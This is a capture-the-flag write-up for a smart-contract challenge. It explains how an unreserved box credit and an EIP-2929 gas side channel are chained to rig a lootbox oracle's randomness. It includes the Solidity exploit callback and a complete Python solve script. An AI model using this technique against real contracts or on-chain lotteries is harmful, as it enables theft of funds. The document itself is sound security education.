# Lets Go Gambling! — Web (1000 pts)

**Flag:** `grey{omg_its_a_karambit_case_hardened_blue_gem}`

## Challenge

> I love opening lootboxes! (btw web3 has web in it idc what you say)

**Connection:** `nc challs.nusgreyhats.org 33267` (menu / instance launcher) and `http://challs.nusgreyhats.org:33367/<uuid>` (per-instance RPC).

Handout: `dist-lets_go_gambling.zip` — a single-file Solidity contract pair (`Setup.sol`) plus a Python oracle daemon (`oracle.py`) and Docker/Foundry scaffolding.

## Recon

### Contract surface

`Setup.sol` deploys two contracts:

- **`LetsGoGambling`** — the target. Maintains a 4-slot inventory array `stock[4]` initialised to `[10, 10, 10, 10]` and a mapping `boxes[player]` (paid box credits). Three external entry points:
  - `buy(n)` — pay 1 ETH per box credit.
  - `open()` — emit a `Requested(id)` event; **does not consume the credit yet**.
  - `fulfill(id, random)` — callable only by the oracle; maps `random % 100` to a rarity tier (3 = legendary, 5 % chance), reads `stock[rarity]`, calls `Player(player).gamble()`, then decrements both `stock[rarity]` and `boxes[player]`.
- **`Setup`** — the solve gate. `isSolved()` returns true when `TARGET.legendary() == 10`.

### Oracle daemon

`oracle.py` polls every 200 ms for `Requested` log events and immediately fires a `fulfill(id, secrets.randbelow(100))` transaction, then `evm_mine`. The random value is generated **server-side** and opaque to the player.

### Win condition

The challenge is solved when a player has triggered **10 legendary** fulfillments (`rarity == 3`, i.e., `random < 5`). With a 5 % per-roll rate and only 10 initial box credits, the expected number of rolls needed to collect 10 legendaries vastly exceeds what 10 boxes can cover — unless the box consumption can be subverted.

## Vulnerability / key insight

### Bug 1 — Box credit consumed only after the callback (reentrancy-like duplication of pending requests)

`open()` requires `boxes[msg.sender] != 0` but **does not decrement the credit**. Decrement happens inside `fulfill()`, after the player callback returns. This means a player with 10 ETH (10 credits) can call `open()` **arbitrarily many times** before any `fulfill()` arrives, queuing hundreds of pending request IDs that all map to the same player address. The oracle will faithfully process each one.

### Bug 2 — Warm-storage gas oracle (EIP-2929 side-channel)

`fulfill()` must read `stock[rarity]` before calling `Player(player).gamble()`. Under [EIP-2929](https://eips.ethereum.org/EIPS/eip-2929), a storage slot costs **2100 gas cold** and only **100 gas warm** (already accessed in this transaction). Because `fulfill()` reads `stock[rarity]` first, by the time `gamble()` executes that slot is **warm**. The player callback can measure the gas cost of reading `stock[3]` vs. a known-cold control slot (`stock[0]`, only ever warmed when `rarity == 0`) and distinguish legendary from non-legendary rolls at runtime.

The gas difference is $\Delta = 2100 - 100 = 2000$ gas. The exploit uses a 1000-gas threshold:

$$\texttt{g3} + 1000 < \texttt{g0} \implies \text{legendary roll}$$

where `g3` = gas consumed reading `stock(3)` and `g0` = gas consumed reading `stock(0)`.

### Combined primitive

- Queue hundreds of `open()` requests from a single 10-ETH deposit (Bug 1).
- In the `gamble()` callback measure the gas differential to detect legendary rolls (Bug 2).
- **Revert on non-legendary callbacks** — a reverted callback does NOT consume a box credit (the decrement is after the callback in `fulfill()`), so those pending slots remain live.
- **Accept legendary callbacks** — pass silently; `fulfill()` then decrements one credit and increments `legendary`.

With 10 credits and hundreds of queued requests, the oracle keeps firing fulfillments. Non-legendary ones revert harmlessly; legendary ones pass, each consuming one credit. Once 10 legendaries are accepted, `isSolved()` flips to true.

## Exploitation

### Step 1 — Deploy the exploit contract

The exploit contract `Exploit.sol` is deployed with 10 ETH:

```solidity
constructor(address target_, uint256 requests) payable {
    target = ILetsGoGambling(target_);
    target.buy{value: msg.value}(msg.value / 1 ether);   // buy 10 boxes
    for (uint256 i; i < requests; ++i) {
        target.open();                                    // queue 360 pending requests
    }
}
```

The `gamble()` callback uses the EIP-2929 gas classifier:

```solidity
function gamble() external {
    require(msg.sender == address(target));

    uint256 start = gasleft();
    target.stock(3);                    // warm if rarity==3, cold otherwise
    uint256 g3 = start - gasleft();

    start = gasleft();
    target.stock(0);                    // warm if rarity==0, cold otherwise (always cold here)
    uint256 g0 = start - gasleft();

    require(g3 + 1000 < g0, "not legendary");   // revert unless slot 3 was pre-warmed
}
```

### Step 2 — Wait for the oracle

`solve.py` polls `legendary()` every 0.75 seconds. The oracle fires fulfill transactions every 200 ms. Non-legendary callbacks revert; box credits are preserved. Legendary callbacks pass; `legendary` counter climbs. With 360 pending requests the oracle has ample fuel even against the 5 % hit-rate.

### Step 3 — Retrieve the flag

Once `isSolved()` is true, `solve.py` sends menu action `3` (flag retrieval) with the instance UUID.

### Full solve script

```python
#!/Users/jeromequeck/CTF/.venv/bin/python
import json
import re
import socket
import subprocess
import sys
import time
import shutil
from pathlib import Path

import requests
from eth_account import Account
from eth_utils import keccak
from web3 import Web3


HOST = "challs.nusgreyhats.org"
MENU_PORT = 33267
HTTP_PORT = 33367
HERE = Path(__file__).resolve().parent
SETUP_ABI = [
    {
        "inputs": [],
        "name": "TARGET",
        "outputs": [{"internalType": "contract LetsGoGambling", "name": "", "type": "address"}],
        "stateMutability": "view",
        "type": "function",
    },
    {
        "inputs": [],
        "name": "isSolved",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "view",
        "type": "function",
    },
]
TARGET_ABI = [
    {
        "inputs": [],
        "name": "legendary",
        "outputs": [{"internalType": "uint256", "name": "", "type": "uint256"}],
        "stateMutability": "view",
        "type": "function",
    }
]
EXPLOIT_ABI = [
    {
        "inputs": [{"internalType": "address", "name": "target_", "type": "address"}],
        "stateMutability": "payable",
        "type": "constructor",
    },
    {
        "inputs": [{"internalType": "uint256", "name": "n", "type": "uint256"}],
        "name": "spam",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function",
    },
]


def recv_all(sock, timeout=120):
    sock.setblocking(False)
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        try:
            data = sock.recv(4096)
            if not data:
                break
            buf += data
            text = buf.decode(errors="replace")
            if "setup contract:" in text:
                return text
        except BlockingIOError:
            time.sleep(0.1)
    return buf.decode(errors="replace")


def menu(action, extra=None, timeout=180):
    s = socket.create_connection((HOST, MENU_PORT), timeout=20)
    s.recv(4096)
    s.sendall(str(action).encode() + b"\n")
    if extra is not None:
        time.sleep(0.2)
        s.sendall(extra.encode() + b"\n")
    text = recv_all(s, timeout)
    s.close()
    return text


def launch():
    text = menu(1, timeout=240)
    print(text, flush=True)
    uuid = re.search(r"uuid:\s*([0-9a-f-]{36})", text)
    pk = re.search(r"private key:\s*(0x[0-9a-fA-F]+)", text)
    setup = re.search(r"setup contract:\s*(0x[0-9a-fA-F]{40})", text)
    if not (uuid and pk and setup):
        raise RuntimeError("failed to parse launch output")
    return uuid.group(1), pk.group(1), Web3.to_checksum_address(setup.group(1))


def rpc(uuid):
    return Web3(Web3.HTTPProvider(f"http://{HOST}:{HTTP_PORT}/{uuid}", request_kwargs={"timeout": 10}))


def tx(w3, pk, to, data=b"", value=0, gas=30_000_000):
    acct = Account.from_key(pk)
    raw = {
        "value": value,
        "data": data,
        "gas": gas,
        "gasPrice": 0,
        "nonce": w3.eth.get_transaction_count(acct.address),
        "chainId": w3.eth.chain_id,
    }
    if to is not None:
        raw["to"] = to
    signed = acct.sign_transaction(raw)
    h = w3.eth.send_raw_transaction(signed.raw_transaction)
    rcpt = w3.eth.wait_for_transaction_receipt(h, timeout=120)
    if rcpt.status != 1:
        raise RuntimeError(f"tx reverted: {h.hex()}")
    return rcpt


def compile_exploit():
    artifact = HERE / "out" / "Exploit.sol" / "Exploit.json"
    if not shutil.which("forge") and artifact.exists():
        data = json.loads(artifact.read_text())
        return data["bytecode"]["object"], data["abi"]
    cmd = ["forge", "build", "--root", str(HERE), "--contracts", str(HERE / "src")]
    subprocess.check_call(cmd, cwd=HERE)
    data = json.loads(artifact.read_text())
    return data["bytecode"]["object"], data["abi"]


def get_flag(uuid):
    text = menu(3, uuid, timeout=30)
    print(text, flush=True)
    m = re.search(r"grey\{[^}]+\}", text)
    return m.group(0) if m else None


def call_retry(fn, tries=8, delay=1):
    last = None
    for _ in range(tries):
        try:
            return fn()
        except Exception as e:
            last = e
            time.sleep(delay)
    raise last


def find_oracle(w3, setup_addr):
    latest = w3.eth.block_number
    for b in range(max(0, latest - 30), latest + 1):
        block = w3.eth.get_block(b, full_transactions=True)
        for t in block.transactions:
            if t["to"] is None:
                rcpt = w3.eth.get_transaction_receipt(t["hash"])
                if rcpt.contractAddress and rcpt.contractAddress.lower() == setup_addr.lower():
                    return t["from"]
    raise RuntimeError("could not find setup deployer/oracle")


def main():
    if len(sys.argv) == 4:
        uuid, pk, setup_addr = sys.argv[1], sys.argv[2], Web3.to_checksum_address(sys.argv[3])
    else:
        uuid, pk, setup_addr = launch()

    bytecode, exploit_abi = compile_exploit()
    w3 = rpc(uuid)
    player = Account.from_key(pk).address
    setup = w3.eth.contract(address=setup_addr, abi=SETUP_ABI)
    target_addr = setup.functions.TARGET().call()
    target = w3.eth.contract(address=target_addr, abi=TARGET_ABI)
    oracle = find_oracle(w3, setup_addr)
    print(f"uuid={uuid}")
    print(f"player={player}")
    print(f"setup={setup_addr}")
    print(f"target={target_addr}")
    print(f"oracle={oracle}")

    exploit_contract = w3.eth.contract(abi=exploit_abi, bytecode=bytecode)
    deploy_data = exploit_contract.constructor(target_addr, 360).build_transaction({"value": w3.to_wei(10, "ether")})["data"]
    rcpt = tx(w3, pk, None, deploy_data, value=w3.to_wei(10, "ether"))
    exploit_addr = rcpt.contractAddress
    exploit = w3.eth.contract(address=exploit_addr, abi=EXPLOIT_ABI)
    print(f"exploit={exploit_addr}")

    for i in range(105):
        leg = call_retry(lambda: target.functions.legendary().call(), tries=3)
        solved = call_retry(lambda: setup.functions.isSolved().call(), tries=3)
        print(f"legendary={leg} solved={solved}", flush=True)
        if solved:
            flag = get_flag(uuid)
            if flag:
                print(f"FLAG={flag}")
                return 0
            raise RuntimeError("solved but flag not returned")
        time.sleep(0.75)
    raise RuntimeError("not solved before retry budget expired")


if __name__ == "__main__":
    raise SystemExit(main())
```

## Flag + lesson

`grey{omg_its_a_karambit_case_hardened_blue_gem}`

Two independent weaknesses chained together: (1) **premature `require` without state reservation** — `open()` gates on `boxes[msg.sender] != 0` but never reserves the credit, so one deposit funds arbitrarily many pending oracle requests; (2) **EIP-2929 warm-storage as an in-transaction side channel** — because `fulfill()` reads `stock[rarity]` before calling `gamble()`, the rarity slot is warm during the callback, leaking the roll outcome via gas cost ($\Delta \approx 2000$ gas). Combining revert-on-non-legendary (credit preserved) with pass-on-legendary (credit consumed, counter incremented) turns a probabilistic 5 % drop-rate into a near-certain eventual win given enough queued requests. The lesson: **any check-effects-interactions violation that defers state mutation until after an external call creates an implicit credit reservation gap; and EVM gas accounting post-EIP-2929 is observable within the same transaction, making storage-access order a subtle information channel.**
